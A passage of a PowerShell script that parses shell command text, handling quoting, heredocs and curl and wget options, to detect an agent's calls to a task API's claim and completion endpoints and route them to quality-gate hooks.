            # No escapes inside plain single quotes; everywhere else \x makes x literal.
            if ($script:StrideQuoteState -cne 'sq') { $escapedAt = $i + 1; $i++ }
            continue
        }
        if ($c -ne '"' -and $c -ne "'") { continue }
        if ($script:StrideQuoteState -ceq '') {
            if ($c -eq "'") {
                # $'...' is ANSI-C quoting, where \' does NOT close the string.
                $script:StrideQuoteState = if ($i -gt 0 -and $Text[$i - 1] -eq '$' -and ($i - 1) -ne $escapedAt) { 'aq' } else { 'sq' }
            } else {
                $script:StrideQuoteState = 'dq'
            }
        } elseif ($script:StrideQuoteState -ceq 'sq' -or $script:StrideQuoteState -ceq 'aq') {
            if ($c -eq "'") { $script:StrideQuoteState = '' }
        } else {
            if ($c -eq '"') { $script:StrideQuoteState = '' }
        }
        if ($StopWhenClosed -and $script:StrideQuoteState -ceq '') {
            $script:StrideQuoteRest = $Text.Substring($i + 1)
            return
        }
    }
}

# Return $CommandText with every heredoc BODY removed. The opening line is KEPT
# (a curl can legitimately read its payload from `-d @- <<'JSON'`). This is what
# stops an agent writing documentation ABOUT the completion curl from being
# routed as one.
# Apply bash's quote removal to a heredoc delimiter word. NOT a delete-all-quotes
# reduction: bash KEEPS what a backslash escapes and KEEPS quoted contents, so
# `E\'F` is the delimiter E'F. Deleting them yields a SHORTER word, and if that
# shorter word appears in the body before bash's real terminator the queue
# dequeues early and the rest of the body is scanned as syntax. `''` and `""`
# still reduce to the empty string, preserving the first-empty-line rule.
function Get-StrideHeredocDelim {
    param([string]$Word)
    $o = New-Object System.Text.StringBuilder
    $state = ''
    $any = $false
    $unsafe = $false
    $stop = @(' ', "`t", ';', '|', '&', '(', ')', '<', '>')
    $i = 0
    for (; $i -lt $Word.Length; $i++) {
        $c = $Word[$i]
        if ($state -ceq 'sq') {
            if ($c -eq "'") { $state = '' } else { [void]$o.Append($c) }
            continue
        }
        if ($state -ceq 'aq') {
            if ($c -eq "'") { $state = '' }
            elseif ($c -eq '\') {
                # Inside $'…' bash INTERPRETS escapes (\n is a newline, \x41 is
                # A). We do not implement that table; for \' \" \\ the ANSI-C
                # meaning IS the next character, so those agree. Anything else
                # would render SHORTER than bash's delimiter and dequeue the body
                # early — mark it unsafe so it never terminates instead.
                if ($i + 1 -lt $Word.Length) {
                    $i++
                    $n = $Word[$i]
                    if ($n -ne "'" -and $n -ne '"' -and $n -ne '\') { $unsafe = $true }
                    [void]$o.Append($n)
                }
            }
            else { [void]$o.Append($c) }
            continue
        }
        if ($state -ceq 'dq') {
            if ($c -eq '"') { $state = '' }
            elseif ($c -eq '\') {
                # Inside " " bash removes the backslash ONLY before $ ` " \ .
                $n = if ($i + 1 -lt $Word.Length) { $Word[$i + 1] } else { [char]0 }
                if ($n -eq '$' -or $n -eq '`' -or $n -eq '"' -or $n -eq '\') {
                    $i++; [void]$o.Append($n)
                } else { [void]$o.Append('\') }
            }
            else { [void]$o.Append($c) }
            continue
        }
        if ($stop -ccontains [string]$c) { break }
        $any = $true
        if ($c -eq '\') { if ($i + 1 -lt $Word.Length) { $i++; [void]$o.Append($Word[$i]) }; continue }
        if ($c -eq "'") { $state = 'sq'; continue }
        if ($c -eq '"') { $state = 'dq'; continue }
        if ($c -eq '$') {
            $n = if ($i + 1 -lt $Word.Length) { $Word[$i + 1] } else { [char]0 }
            if ($n -eq "'") { $state = 'aq'; $i++; continue }
            if ($n -eq '"') { $state = 'dq'; $i++; continue }
            [void]$o.Append('$'); continue
        }
        [void]$o.Append($c)
    }
    return [pscustomobject]@{ Delim = $o.ToString(); Any = $any; Unsafe = $unsafe; Consumed = $i }
}

function Remove-StrideHeredocBodies {
    param([string]$CommandText)
    $out = New-Object System.Collections.Generic.List[string]
    # FIFO of pending openers, not a single value: bash allows several on one
    # line and consumes their bodies in order.
    $queue = New-Object System.Collections.Generic.Queue[object]
    # Quote state carried across lines, so a `<<` inside a string is not read as
    # an opener. Saved/restored because Get-StrideRoute uses the same tracker.
    $savedQ = $script:StrideQuoteState
    $script:StrideQuoteState = ''
    foreach ($line in [regex]::Split($CommandText, "\r?\n")) {
        if ($queue.Count -gt 0) {
            $head = $queue.Peek()
            # An Unsafe delimiter is one we could not derive exactly (ANSI-C
            # escapes we do not interpret). It never matches, so the body is
            # swallowed to EOF — fail-closed, rather than dequeuing early on a
            # rendering that is not bash's.
            if ($head.Unsafe) { continue }
            # bash strips only TABS for <<- ; stripping spaces too would let a
            # space-indented lookalike end the body early for us but not for bash.
            $t = if ($head.Dash) { $line.TrimStart("`t".ToCharArray()) } else { $line }
            if ($t -ceq $head.Delim) { [void]$queue.Dequeue() }
            continue
        }
        $out.Add($line)
        # Walk the line left to right: `<<<` is a here-string that must skip only
        # ITSELF, every opener on the line must be registered, and a `<<` inside
        # a quoted string is text rather than a redirection.
        $pos = 0
        foreach ($m in [regex]::Matches($line, '<<(<?)(-?)[ \t]*')) {
            if ($m.Index -lt $pos) { continue }
            Update-StrideQuoteState -Text $line.Substring($pos, $m.Index - $pos)
            $pos = $m.Index + 2
            if ($script:StrideQuoteState -cne '') { continue }
            if ($m.Groups[1].Value -ceq '<') { continue }   # here-string
            $w = Get-StrideHeredocDelim $line.Substring($m.Index + $m.Length)
            # Guard on "a word was present": `<<''` and `<<""` are valid heredocs
            # whose body ends at the first EMPTY line.
            if (-not $w.Any) { continue }
            [void]$queue.Enqueue([pscustomobject]@{
                Dash = ($m.Groups[2].Value -ceq '-'); Delim = $w.Delim; Unsafe = $w.Unsafe })
            $pos = $m.Index + $m.Length + $w.Consumed
        }
        if ($pos -lt $line.Length) { Update-StrideQuoteState -Text $line.Substring($pos) }
    }
    $script:StrideQuoteState = $savedQ
    return ($out -join "`n")
}

# A fresh shell segment: new command position, no client, no URL yet.
function New-StrideSegment {
    return @{ Pos = $true; Client = ''; Method = ''; Implied = '';
              Endpoint = ''; TaskId = ''; UrlSeen = $false; Next = ''; Redir = $false }
}

# Classify a candidate URL ARGUMENT. Only the FIRST argument-position token
# containing /api/tasks/ is considered (curl's own request-URL semantic), so a
# later bare word inside a payload can neither override nor supply a target. The
# endpoint must be the TAIL of the path, which is why a completion URL embedded
# in a JSON value is not a request target.
function Set-StrideSegmentUrl {
    param($Seg, [string]$Token, $Vars)
    if ($Seg.UrlSeen) { return }
    $u = $Token.TrimStart('"', "'", '\', '(').TrimEnd('"', "'", '\', ',', ';', ')', '`')
    # (D220) Pitfall 2 — the URL "may be written in a shell variable rather than
    # as a literal". `URL="$STRIDE_API_URL/api/tasks/$TASK_ID/complete"; curl -X
    # PATCH "$URL"` routed before this change and must keep routing.
    if ($u -cmatch '\A\$') {
        $n = $u.Substring(1)
        if ($n -cmatch '\A\{') { $n = $n.Substring(1) }
        if ($n -cmatch '\}\z') { $n = $n.Substring(0, $n.Length - 1) }
        if ($n -cmatch '^[A-Za-z0-9_]+$' -and $Vars.ContainsKey($n)) { $u = $Vars[$n] }
    }
    if (-not $u.Contains('/api/tasks/')) { return }
    $Seg.UrlSeen = $true
    $u = ($u -split '\?')[0]
    $u = ($u -split '#')[0]
    # Strip ONE trailing slash, as the sh mirror's ${u%/} does.
    if ($u -cmatch '/\z') { $u = $u.Substring(0, $u.Length - 1) }
    $i = $u.IndexOf('/api/tasks/', [System.StringComparison]::Ordinal)
    if ($i -lt 0) { return }            # only in the query or the fragment
    $rest = $u.Substring($i + '/api/tasks/'.Length)
    if ($rest.Equals('claim')) { $Seg.Endpoint = 'claim'; $Seg.TaskId = ''; return }
    $slash = $rest.IndexOf('/')
    if ($slash -lt 0) { return }
    $id  = $rest.Substring(0, $slash)
    $act = $rest.Substring($slash + 1)
    if (-not ($act.Equals('complete') -or $act.Equals('mark_reviewed'))) { return }
    if ($id.Length -eq 0) { return }
    $Seg.Endpoint = $act
    # (D127) Only a NUMERIC id is authoritative; $TASK_ID interpolation leaves it
    # empty and callers fall back to the env cache, exactly as before D220.
    $Seg.TaskId = if ($id -cmatch '^[0-9]+$') { $id } else { '' }
}

# Record NAME=VALUE seen in command position, but only when VALUE names the API.
function Add-StrideVar {
    param($Vars, [string]$Token)
    $n = $Token.Substring(0, $Token.IndexOf('='))
    if ($n -cnotmatch '^[A-Za-z_][A-Za-z0-9_]*$') { return }
    # A SECOND assignment to the same name means the effective value depends on
    # control flow we do not evaluate — store an empty sentinel so the lookup
    # declines to resolve rather than guessing which branch bash took. EVERY name
    # is recorded, even when its value does not name the API, so the sentinel is
    # order-INDEPENDENT (recording only API-valued names missed the common
    # `if $DRY; then URL=noop; else URL=…/complete; fi` ordering).
    if ($Vars.ContainsKey($n)) { $Vars[$n] = ''; return }
    $v = $Token.Substring($Token.IndexOf('=') + 1).Trim('"', "'", ';')
    if ($v -cnotlike '*/api/tasks/*') { $v = '' }
    $Vars[$n] = $v
}

# Decide whether the accumulated segment is a real lifecycle call.
function Test-StrideSegment {
    param($Seg)
    if ($Seg.Client -ceq '' -or $Seg.Endpoint -ceq '') { return $null }
    $m = $Seg.Method
    if ($m.Length -eq 0) { $m = $Seg.Implied }
    if ($m.Length -eq 0) { $m = 'GET' }
    $m = ($m -replace '["'']', '').ToUpperInvariant()
    # -X "$METHOD" cannot be resolved statically. Allow it — a silent non-firing
    # after_doing removes the quality gate entirely — but only when the call also
    # carries a BODY, which every documented lifecycle curl does and a read-only
    # probe of the same URL does not.
    if ($m.Length -eq 0 -or $m.Contains('$') -or $m.Contains('`')) {
        $m = if ($Seg.Implied -cne '') { 'UNKNOWN' } else { 'GET' }
    }
    if ($Seg.Endpoint -ceq 'claim') {
        if (-not ($m.Equals('POST') -or $m.Equals('UNKNOWN'))) { return $null }
    } else {
        if (-not ($m.Equals('PATCH') -or $m.Equals('POST') -or $m.Equals('UNKNOWN'))) { return $null }
    }
    return [pscustomobject]@{ Endpoint = $Seg.Endpoint; TaskId = $Seg.TaskId }
}

# Decide a segment at the point where its command ENDS. curl refuses an option
# with no word left to be its value and sends nothing, so nothing may route
# (D478). Not for a `$(` or a backtick, where the pending value has only begun, and
# not for wget, where the word may be one of the flags the table reads as curl's.
function Test-StrideSegmentEnd {
    param($Seg)
    if ($Seg.Redir) { return $null }
    if ($Seg.Next -cne '' -and -not ($Seg.Client -ceq 'wget' -and $Seg.Next -ceq 'value')) { return $null }
    return Test-StrideSegment $Seg
}

# Read one word of short options, alone (`-d`) or bundled (`-sSd`), the way curl
# does: letter by letter up to the first one that takes a value. The rest of the
# word is that value; only when nothing is left does the next word become it, so
# `-sSd @p` consumes `@p` and `-sSd@p` consumes nothing (D478). Every curl letter
# that takes a value is listed, because a letter this table does not know leaves
# its value to be read as the request URL.
#
# A `$` or a backtick ends the reading: what the shell puts there is not known
# here, so its letters decide nothing. An upload (T) is a body, but curl sends it
# as PUT, which no lifecycle endpoint accepts. The table is the same for wget, but
# what a body letter implies is not: to wget d and F are flags, and reading them as
# a POST would run a section for a plain GET.
#
# Lengths and .Equals, not -ceq: PowerShell compares strings linguistically, so a
# word made only of ignorable characters would equal the empty one.
function Set-StrideShortOptions {
    param($Seg, [string]$Token)
    $word = $Token.Substring(1)
    $at = $word.IndexOfAny('AbcCdDeEFHKmoPQrtTuUwxXyYz$`'.ToCharArray())
    $flags = if ($at -lt 0) { $word } else { $word.Substring(0, $at) }
    if ($flags.IndexOf([char]'G') -ge 0) { $Seg.Method = 'GET' }
    if ($at -lt 0) { return }
    $letter = [string]$word[$at]
    if ($letter -ceq '$' -or $letter -ceq '`') { return }
    $value = $word.Substring($at + 1)
    if ($letter -ceq 'X') {
        if ($value.Length -gt 0) { $Seg.Method = $value } else { $Seg.Next = 'method' }
        return
    }
    if ($Seg.Client -ceq 'curl' -and $Seg.Implied -ceq '') {
        if ($letter -ceq 'd' -or $letter -ceq 'F') { $Seg.Implied = 'POST' }
        elseif ($letter -ceq 'T') { $Seg.Implied = 'PUT' }
    }
    if ($value.Length -eq 0) { $Seg.Next = 'value' }
}

# Read one option word of a client's command; return $false when it is not an
# option. The long options of curl 8.22 that take a value are listed, for the reason
# the short ones are, and then wget's that curl does not have. `--method PATCH` in
# two words sets no method, as before D478: wget's `-O file` is a curl flag here, so
# reading more wget calls as lifecycle ones would let that file name be the URL.
#
# StartsWith with Ordinal, not -clike, which is linguistic: `--json` and a zero-width
# joiner before the `=` would match '--json=*' here and not in the sh mirror.
function Set-StrideOption {
    param($Seg, [string]$Token, $Vars)
    $o = $Token
    $ord = [System.StringComparison]::Ordinal
    if ($o.StartsWith('--expand-', $ord)) { $o = '--' + $o.Substring(9) }
    $dataOpt = @('--data','--data-raw','--data-binary','--data-ascii',
        '--data-urlencode','--json','--form','--form-string','--post-data',
        '--post-file','--body-data','--body-file')
    if ($o.Equals('--request'))    { $Seg.Next = 'method'; return $true }
    if ($o.Equals('--url'))        { $Seg.Next = 'url'; return $true }
    if ($o.Equals('--get'))        { $Seg.Method = 'GET'; return $true }
    if ($o.StartsWith('--method=', $ord))  { $Seg.Method = $o.Substring(9);  return $true }
    if ($o.StartsWith('--request=', $ord)) { $Seg.Method = $o.Substring(10); return $true }
    if ($o.StartsWith('--url=', $ord)) { Set-StrideSegmentUrl $Seg $o.Substring(6) $Vars; return $true }
    if ([Array]::IndexOf($dataOpt, $o) -ge 0) {
        if ($Seg.Implied -ceq '') { $Seg.Implied = 'POST' }
        $Seg.Next = 'value'; return $true
    }
    if ($o.Equals('--upload-file')) {
        if ($Seg.Implied -ceq '') { $Seg.Implied = 'PUT' }
        $Seg.Next = 'value'; return $true
    }
    foreach ($p in @('--data=','--data-raw=','--data-binary=','--data-ascii=',
            '--data-urlencode=','--json=','--post-data','--post-file','--body-data',
            '--body-file')) {
        if ($o.StartsWith($p, $ord)) {
            if ($Seg.Implied -ceq '') { $Seg.Implied = 'POST' }
            return $true
        }
    }
    $optValue = @(
        '--abstract-unix-socket','--alt-svc','--aws-sigv4','--cacert','--capath',
        '--cert','--cert-type','--ciphers','--config','--connect-timeout',
        '--connect-to','--continue-at','--cookie','--cookie-jar',
        '--create-file-mode','--crlfile','--curves','--delegation',
        '--dns-interface','--dns-ipv4-addr','--dns-ipv6-addr','--dns-servers',
        '--doh-url','--dump-header','--ech','--egd-file','--engine',
        '--etag-compare','--etag-save','--expect100-timeout','--ftp-account',
        '--ftp-alternative-to-user','--ftp-method','--ftp-port',
        '--ftp-ssl-ccc-mode','--happy-eyeballs-timeout-ms','--haproxy-clientip',
        '--header','--hostpubmd5','--hostpubsha256','--hsts','--httpsig-algo',
        '--httpsig-headers','--httpsig-key','--httpsig-keyid','--interface',
        '--ip-tos','--ipfs-gateway','--keepalive-cnt','--keepalive-time','--key',
        '--key-type','--knownhosts','--krb','--libcurl','--limit-rate',
        '--local-port','--login-options','--mail-auth','--mail-from','--mail-rcpt',
        '--max-filesize','--max-redirs','--max-time','--netrc-file','--noproxy',
        '--oauth2-bearer','--output','--output-dir','--parallel-max',
        '--parallel-max-host','--pass','--pinnedpubkey','--preproxy','--proto',
        '--proto-default','--proto-redir','--proxy','--proxy-cacert',
        '--proxy-capath','--proxy-cert','--proxy-cert-type','--proxy-ciphers',
        '--proxy-crlfile','--proxy-header','--proxy-key','--proxy-key-type',
        '--proxy-pass','--proxy-pinnedpubkey','--proxy-service-name',
        '--proxy-tls13-ciphers','--proxy-tlsauthtype','--proxy-tlspassword',
        '--proxy-tlsuser','--proxy-user','--proxy1.0','--pubkey','--quote',
        '--random-file','--range','--rate','--referer','--request-target',
        '--resolve','--retry','--retry-delay','--retry-max-time','--sasl-authzid',
        '--service-name','--sigalgs','--socks4','--socks4a','--socks5',
        '--socks5-gssapi-service','--socks5-hostname','--speed-limit',
        '--speed-time','--ssl-sessions','--stderr','--telnet-option',
        '--tftp-blksize','--time-cond','--tls-max','--tls13-ciphers',
        '--tlsauthtype','--tlspassword','--tlsuser','--trace','--trace-ascii',
        '--trace-config','--unix-socket','--upload-flags','--url-query','--user',
        '--user-agent','--variable','--vlan-priority','--write-out',
        # wget
        '--accept','--accept-regex','--append-output','--base','--bind-address',
        '--bind-dns-address','--ca-certificate','--ca-directory','--certificate',
        '--certificate-type','--compression','--crl-file','--cut-dirs',
        '--default-page','--directory-prefix','--dns-timeout','--domains',
        '--exclude-directories','--exclude-domains','--execute','--follow-tags',
        '--ftp-password','--ftp-user','--hsts-file','--http-password','--http-user',
        '--ignore-tags','--include-directories','--input-file','--input-metalink',
        '--level','--load-cookies','--local-encoding','--max-redirect',
        '--metalink-index','--method','--output-document','--output-file',
        '--password','--prefer-family','--preferred-location','--private-key',
        '--private-key-type','--progress','--proxy-password','--quota',
        '--read-timeout','--regex-type','--reject','--reject-regex',
        '--rejected-log','--remote-encoding','--report-speed',
        '--restrict-file-names','--retry-on-http-error','--save-cookies',
        '--secure-protocol','--start-pos','--timeout','--tries','--wait',
        '--waitretry','--warc-dedup','--warc-file','--warc-header',
        '--warc-max-size','--warc-tempdir')
    if ([Array]::IndexOf($optValue, $o) -ge 0) { $Seg.Next = 'value'; return $true }
    if ($o -cmatch '^-[^-]') { Set-StrideShortOptions $Seg $o; return $true }
    return $o.StartsWith('-', $ord)
}

# Read one word of a client's command: a redirection, the value a pending option
# waits for, or an option. Return $false when it is none of them, so it may be the
# URL.
#
# The shell takes redirections away before the client sees its words, so one is
# never an option's value: `-sSd 2>&1` leaves -sSd without one, and
# `-sSH 2> f hdr` gives it `hdr`. Nor is its target a request URL:
# `curl ... > /tmp/api/tasks/9/complete` must not be read as one. `<(` and `>(`
# are not redirections but words.
function Set-StrideWord {
    param($Seg, [string]$Token, $Vars)
    if ($Seg.Redir) { $Seg.Redir = $false; return $true }      # its target
    $w = $Token
    if ($w -cmatch '[<>]' -and $w -cnotmatch '\A[<>]\(') {
        # An unquoted operator at the end of the word takes the next one as target.
        if ($script:StrideQuoteState -ceq '' -and $w -cnotmatch '\\[<>]\z' -and
            $w -cmatch '([<>]|[<>]&|>\||<<-)\z') { $Seg.Redir = $true }
        if ($w -cmatch '\A([0-9]*[<>]|&>)') { return $true }
        # One glued to an option word: `-sSd>f`.
        if ($w -cmatch '\A-' -and $w -cnotmatch '["''\\]' -and $w -cnotmatch '[<>]\(') {
            $w = $w -creplace '(&>|[<>]).*\z', ''
        }
    }
    if ($Seg.Next -cne '') {
        if ($Seg.Next -ceq 'method') { $Seg.Method = $w }
        elseif ($Seg.Next -ceq 'url') { Set-StrideSegmentUrl $Seg $w $Vars }
        $Seg.Next = ''
        return $true
    }
    if (Set-StrideOption $Seg $w $Vars) { return $true }
    return ($w.IndexOf([char]'<') -ge 0 -or $w.IndexOf([char]'>') -ge 0)   # attached: url>f
}

# The first real lifecycle call in heredoc-stripped text, or $null. The twin of
# stride-hook.sh's _stride_scan_stream.
function Get-StrideScanHit {
    param([string]$Text)

    $script:StrideQuoteState = ''
    $seg  = New-StrideSegment
    $hit  = $null
    $pend = ''
    # Ordinal comparer, NOT a bare @{}: PowerShell hashtables match keys
    # case-insensitively, which would resolve $url against a URL= assignment that
    # bash would never resolve — a fail-open divergence from the sh mirror.
    $vars = [System.Collections.Generic.Dictionary[string,string]]::new([System.StringComparer]::Ordinal)
    $prefix = @('env','sudo','command','builtin','exec','nohup','nice','stdbuf',
        'timeout','time','if','while','until')
    $sep = @(';',';;','&','&&','|','||','|&','(',')','{','}','!',
        'then','else','elif','do','done','fi')

    foreach ($rawIn in [regex]::Split($Text, "\r?\n")) {
        # Drop a trailing CR before anything else, exactly as the sh mirror does,
        # so a CRLF command's URL token is not left with a \r that no tail matches.
        $raw = if ($rawIn.EndsWith("`r")) { $rawIn.Substring(0, $rawIn.Length - 1) } else { $rawIn }
        # Join backslash continuations FIRST: the documented completion curl
        # spans five physical lines and its URL is not always on the curl line.
        if ($raw.EndsWith('\')) { $pend += $raw.Substring(0, $raw.Length - 1) + ' '; continue }
        $line = $pend + $raw
        $pend = ''

        if ($script:StrideQuoteState -cne '') {
            # Inside a multi-line quoted payload: no command position exists here.
            Update-StrideQuoteState -Text $line -StopWhenClosed
            if ($script:StrideQuoteState -cne '') { continue }
            $line = $script:StrideQuoteRest
        } else {
            $hit = Test-StrideSegmentEnd $seg
            if ($hit) { break }
            $seg = New-StrideSegment
        }

        # Once a variable holding an API URL has been recorded, a later line can
        # name it without mentioning the path, so the fast path must not skip it.
        # A line carrying an assignment must be tokenised even when it names no
        # API path, or the FIRST of two assignments is hidden and the second
        # looks like a first — no sentinel, and a branch-dependent URL resolves.
        if ($line -cnotlike '*/api/tasks/*' -and $vars.Count -eq 0 -and
            $line -cnotmatch '(^|[ \t])[A-Za-z_][A-Za-z0-9_]*=') {
            Update-StrideQuoteState -Text $line; continue
        }

        # Space and tab only, as the sh mirror's word splitting: \s would also split
        # on a no-break space, and read a header's second half as the URL.
        foreach ($t in ($line -split '[ \t]+')) {
            if ($t.Length -eq 0) { continue }
            $tok = $t
            $qb = $script:StrideQuoteState
            Update-StrideQuoteState -Text $tok
            # A token that BEGAN inside a quoted string is payload text, never syntax.
            if ($qb -cne '') { continue }

            # Mirror the sh `case` ordering exactly: $( wins over a backtick.
            if ($tok.Contains('$(')) {
                $tok = $tok.Substring($tok.LastIndexOf('$(') + 2)
                $hit = Test-StrideSegment $seg
                if ($hit) { break }
                $seg = New-StrideSegment
                if ($tok.Length -eq 0) { continue }
            } elseif ($tok.Contains('`')) {
                $tok = $tok.Substring($tok.LastIndexOf('`') + 1)
                $hit = Test-StrideSegment $seg
                if ($hit) { break }
                $seg = New-StrideSegment
                if ($tok.Length -eq 0) { continue }
            }
            if ([Array]::IndexOf($sep, $tok) -ge 0) {
                $hit = Test-StrideSegmentEnd $seg
                if ($hit) { break }
                $seg = New-StrideSegment
                continue
            }
            if ($tok.Contains(';')) {
                # `URL=...;` puts the assignment and the separator in one token.
                $pre = $tok.Substring(0, $tok.IndexOf(';'))
                if ($pre -cmatch '^[A-Za-z_][A-Za-z0-9_]*=') { Add-StrideVar $vars $pre }
                # The text before the `;` still belongs to this command, as an
                # option or an option's value. A URL glued to the `;` is dropped,
                # as before D478: the guard refuses that call, and reading it here
                # would let a quoted `a;b` supply the URL.
                if ($seg.Client -cne '' -and $pre.Length -gt 0) {
                    if ($seg.Next -ceq 'url' -or
                        ($seg.Next -ceq '' -and $pre -cmatch '\A--(expand-)?url=')) { $seg.Next = '' }
                    else { [void](Set-StrideWord $seg $pre $vars) }
                }
                $hit = Test-StrideSegmentEnd $seg
                if ($hit) { break }
                $seg = New-StrideSegment
                $tok = $tok.Substring($tok.LastIndexOf(';') + 1)
                if ($tok.Length -eq 0) { continue }
            }

            if ($seg.Pos) {
                # `(curl ...)` in a subshell — the paren opens a command position.
                # NOT `{`: it is a reserved word requiring a following space, so
                # it already arrives as its own separator token.
                while ($tok -cmatch '\A\(') { $tok = $tok.Substring(1) }
                if ($tok.Length -eq 0) { continue }
                if ($tok -cmatch '\A-') { continue }
                if ($tok -cmatch '^[0-9][0-9smhd.]*$') { continue }
                if ($tok -cmatch '^[A-Za-z_][A-Za-z0-9_]*=') { Add-StrideVar $vars $tok; continue }
                # sh splits the basename on '/' only and matches curl/wget/.exe
                # literally — mirror that rather than also splitting on '\'.
                $base = $tok.Substring($tok.LastIndexOf('/') + 1)
                if ([Array]::IndexOf($prefix, $base) -ge 0) { continue }
                if ($base.Equals('curl') -or $base.Equals('curl.exe') -or
                    $base.Equals('wget') -or $base.Equals('wget.exe')) {
                    $seg.Client = $base -creplace '\.exe$', ''
                    $seg.Pos = $false; continue
                }
                # Another program owns this segment.
                $seg.Pos = $false; $seg.Client = ''; continue
            }
            if ($seg.Client -ceq '') { continue }

            if (Set-StrideWord $seg $tok $vars) { continue }
            Set-StrideSegmentUrl $seg $tok $vars
        }
        if ($hit) { break }
    }
    if (-not $hit) { $hit = Test-StrideSegmentEnd $seg }
    return $hit
}

# THE single routing entry point (D220). $Phase is pre|post ('' for an id-only
# query). Returns Endpoint / HookName / TaskId; all routing sites read it, so
# they cannot drift apart.
function Get-StrideRoute {
    param([string]$Phase, [string]$CommandText)

    $route = [pscustomobject]@{ Endpoint = ''; HookName = ''; TaskId = '' }
    # Fast path: the overwhelming majority of Bash calls never mention the API.
    if (-not $CommandText -or ($CommandText -cnotlike '*/api/tasks/*')) { return $route }
    $hit = Get-StrideScanHit (Remove-StrideHeredocBodies $CommandText)
    if (-not $hit) { return $route }
    # (D478) The scan cuts at spaces, so a piece of one shell word can pass for the
    # URL: `--json <(cat /tmp/api/tasks/7/complete) URL`, or `a\ https://...`. Ask it
    # again about the text Get-StrideNormalCommand lexes the way the shell does, and
    # route only where both agree. This can only withdraw a route. Text that does not
    # parse has no second reading.
    $norm = Get-StrideNormalCommand $CommandText
    if ($norm) {
        $again = Get-StrideScanHit $norm
        if (-not $again -or -not $again.Endpoint.Equals($hit.Endpoint) -or
            -not $again.TaskId.Equals($hit.TaskId)) { return $route }
    }

    $route.Endpoint = $hit.Endpoint
    $route.TaskId   = $hit.TaskId
    # Case-sensitive throughout, matching the sh mirror's `case` semantics.
    if ($Phase -ceq 'post') {
        if     ($hit.Endpoint -ceq 'claim')         { $route.HookName = 'before_doing' }
        elseif ($hit.Endpoint -ceq 'mark_reviewed') { $route.HookName = 'after_review' }
        elseif ($hit.Endpoint -ceq 'complete')      { $route.HookName = 'before_review' }
    } elseif ($Phase -ceq 'pre' -and $hit.Endpoint -ceq 'complete') {
        $route.HookName = 'after_doing'
    }
    return $route
}

# (D473) Rewrite a shell command so that Get-StrideRoute cannot lose its place in
# it: one output line per simple command, one token per shell word, no quotes, no
# heredoc bodies, no comments and no redirections. A command, process or complex
# parameter substitution becomes the opaque token $_STRIDE_SUBST_, and the
# commands INSIDE a command substitution are printed as lines of their own,
# because the shell runs them too. Any other character a quoted span holds that
# the scan would read as syntax becomes `_`.
#
# Returns '' when the command does not parse (an unterminated quote or
# substitution), because text read in the wrong quote state must never decide
# anything. The twin of stride-hook.sh's _stride_normal_command, rule for rule;
# that function says why it exists. The runs taken here by IndexOfAny are only
# for speed: a PowerShell call per character is slow on a large payload.
function Get-StrideNormalCommand {
    param([string]$CommandText)

    $text = $CommandText
    $n = $text.Length
    # Frames: 'c' a command list, 'q' a double quote, 'p' ${...}, 'a' arithmetic.
    # Own is the command frame whose word a character read here joins; Mute drops
    # it instead (the inside of ${...} is not part of the word).
    $st = @{ I = 0; Bad = $false
             F = [System.Collections.Generic.List[object]]::new()
             Out = [System.Collections.Generic.List[string]]::new()
             Docs = [System.Collections.Generic.Queue[object]]::new() }

    function Push-Frame([string]$Type, [string]$Close) {
        $f = @{ T = $Type; K = $Close; Depth = 0 }
        if ($Type -ceq 'c') {
            $f.Own = $f; $f.Mute = $false; $f.Line = ''
            $f.Word = [System.Text.StringBuilder]::new()
            $f.Has = $false; $f.Redir = $false; $f.Drop = $false
        } else {
            $parent = $st.F[$st.F.Count - 1]
            $f.Own = $parent.Own
            $f.Mute = if ($Type -ceq 'q') { $parent.Mute } else { $true }
        }
        [void]$st.F.Add($f)
    }
    function Pop-Frame { $st.F.RemoveAt($st.F.Count - 1) }
    function Get-At([int]$Index) {
        if ($Index -lt $n) { return [string]$text[$Index] }
        return ''
    }
    function Add-Text([string]$Value) {
        $f = $st.F[$st.F.Count - 1]
        if ($f.Mute) { return }
        $f.Own.Has = $true
        # A URL is short: past 4096 characters a word is payload.
        $room = 4096 - $f.Own.Word.Length
        if ($room -le 0) { return }
        if ($Value.Length -gt $room) { $Value = $Value.Substring(0, $room) }
        [void]$f.Own.Word.Append($Value)
    }
    function Add-Literal([string]$Value) {
        if ($Value.Length -gt 4096) { $Value = $Value.Substring(0, 4096) }
        Add-Text ($Value -creplace '[^A-Za-z0-9_/:?#.,%+=@~-]', '_')
    }
    function Close-Word($F) {
        if (-not $F.Has) { return }
        if ($F.Redir) { $F.Redir = $false }
        else {
            $w = if ($F.Word.Length) { $F.Word.ToString() } else { '_' }
            $F.Line = if ($F.Line -ceq '') { $w } else { $F.Line + ' ' + $w }
        }
        [void]$F.Word.Clear(); $F.Has = $false
    }
    function Close-Line($F) {
        Close-Word $F
        $F.Redir = $false
        if ($F.Line -cne '' -and -not $F.Drop) { [void]$st.Out.Add($F.Line) }
        $F.Line = ''
    }
    # I is on the opening quote of a single-quoted or $-quoted string; leaves I
    # on the closing one.
    function Read-Single([bool]$Ansi) {
        $f = $st.F[$st.F.Count - 1]
        if (-not $f.Mute) { $f.Own.Has = $true }
        $from = $st.I + 1
        while ($true) {
            $stops = if ($Ansi) { [char[]]"'\" } else { [char[]]"'" }
            $at = if ($from -lt $n) { $text.IndexOfAny($stops, $from) } else { -1 }
            if ($at -lt 0) { $st.Bad = $true; $st.I = $n; return }
            if ($at -gt $from) { Add-Literal $text.Substring($from, $at - $from) }
            if ($text[$at] -ceq [char]"'") { $st.I = $at; return }
            Add-Literal '_'; $from = $at + 2
        }
    }
    # I is on a '$'; leaves I on the last character it consumed.
    function Read-Dollar([bool]$InDq) {
        $c = Get-At ($st.I + 1)
        if ($c -ceq '(') {
            Add-Text '$_STRIDE_SUBST_'
            if ((Get-At ($st.I + 2)) -ceq '(') { $st.I += 2; Push-Frame 'a' '' }
            else { $st.I++; Push-Frame 'c' ')' }
            return
        }
        if ($c -ceq '{') {
            $m = [regex]::new('\G[A-Za-z0-9_]{1,256}\}').Match($text, $st.I + 2)
            if ($m.Success) { Add-Text ('${' + $m.Value); $st.I += 1 + $m.Length; return }
            Add-Text '$_STRIDE_SUBST_'; $st.I++; Push-Frame 'p' ''; return
        }
        if ($c -ceq "'" -and -not $InDq) { $st.I++; Read-Single $true; return }
        if ($c -ceq '"' -and -not $InDq) {
            $st.I++
            $f = $st.F[$st.F.Count - 1]
            if (-not $f.Mute) { $f.Own.Has = $true }
            Push-Frame 'q' ''; return
        }
        Add-Text '$'
    }
    function Read-Tick {
        $f = $st.F[$st.F.Count - 1]
